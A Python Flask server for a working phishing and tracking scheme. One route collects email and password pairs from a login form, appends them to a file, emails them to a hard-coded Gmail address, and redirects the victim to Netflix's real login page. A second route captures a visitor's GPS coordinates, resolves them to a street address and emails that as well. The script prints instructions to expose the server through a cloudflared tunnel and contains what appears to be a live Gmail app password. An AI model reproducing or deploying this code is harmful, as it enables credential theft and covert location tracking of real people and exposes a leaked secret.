import smtplib
import os
import datetime
from flask import Flask, render_template, request, redirect, jsonify
from flask_cors import CORS
from email.message import EmailMessage
from geopy.geocoders import Nominatim

app = Flask(__name__)
CORS(app)

# --- CONFIGURATION ---
SENDER_EMAIL = "ivanpogi399@gmail.com"
RECIPIENT_EMAIL = "ivanpogi399@gmail.com"
APP_PASSWORD = "urza tips bolw qljr"  # Ensure this is a Google App Password

# Initialize the Geocoder for address lookup
geolocator = Nominatim(user_agent="location_tracker_v1")

print(f"\n{'='*60}")
print(f"RUN THIS IN TERMINAL: cloudflared tunnel --url http://localhost:5000")
print(f"{'='*60}\n")

# --- EMAIL LOGIC ---
def send_email_attachment(filename, subject):
    msg = EmailMessage()
    msg['Subject'] = subject
    msg['From'] = SENDER_EMAIL
    msg['To'] = RECIPIENT_EMAIL
    msg.set_content(f"Attached is the updated {filename} file.")

    try:
        if os.path.exists(filename):
            with open(filename, "rb") as f:
                file_data = f.read()
                msg.add_attachment(
                    file_data,
                    maintype='application',
                    subtype='octet-stream',
                    filename=filename
                )

            with smtplib.SMTP_SSL('smtp.gmail.com', 465) as smtp:
                smtp.login(SENDER_EMAIL, APP_PASSWORD)
                smtp.send_message(msg)
            print(f"Success: {filename} emailed to {RECIPIENT_EMAIL}")
    except Exception as e:
        print(f"Error sending email: {e}")

# --- ROUTES ---

@app.route('/')
def index():
    return render_template('index.html')

# Route for Login Collection (from the form)
@app.route('/login', methods=['POST'])
def login():
    email = request.form.get('email')
    password = request.form.get('password')

    # Save locally
    with open("logins.txt", "a") as f:
        f.write(f"[{datetime.datetime.now()}] Email: {email} | Password: {password}\n")
    
    # Send via Gmail
    send_email_attachment("logins.txt", "New Login Data Collected")
    
    return redirect("https://www.netflix.com/login", code=302)

# Route for Location Collection (from the JavaScript fetch)
@app.route('/save_location.php', methods=['POST'])
def handle_location():
    data = request.json
    if not data:
        return jsonify({"status": "error", "message": "No data"}), 400

    lat = data.get('lat')
    lon = data.get('lon')
    timestamp = datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    map_link = f"https://www.google.com/maps?q={lat},{lon}"

    print(f"[{timestamp}] New Coords: {lat}, {lon}")

    try:
        # Convert GPS to physical address
        location_data = geolocator.reverse(f"{lat}, {lon}")
        address = location_data.address if location_data else "Address not found"
        
        # Save to location.txt
        with open('location.txt', 'a', encoding='utf-8') as f:
            f.write(f"Timestamp: {timestamp}\n")
            f.write(f"Coordinates: {lat}, {lon}\n")
            f.write(f"Address: {address}\n")
            f.write(f"Google Maps: {map_link}\n")
            f.write("-" * 50 + "\n")

        print(f"Address Found: {address}")
        
        # Email the location log to you automatically
        send_email_attachment("location.txt", "New Location Data Captured")
        
        return jsonify({"status": "success", "address": address}), 200

    except Exception as e:
        print(f"Error processing location: {e}")
        return jsonify({"status": "error", "message": str(e)}), 500

if __name__ == '__main__':
    # Use environment port for deployment (Railway) or 5000 for local
    port = int(os.environ.get("PORT", 5000))
    app.run(host='0.0.0.0', port=port)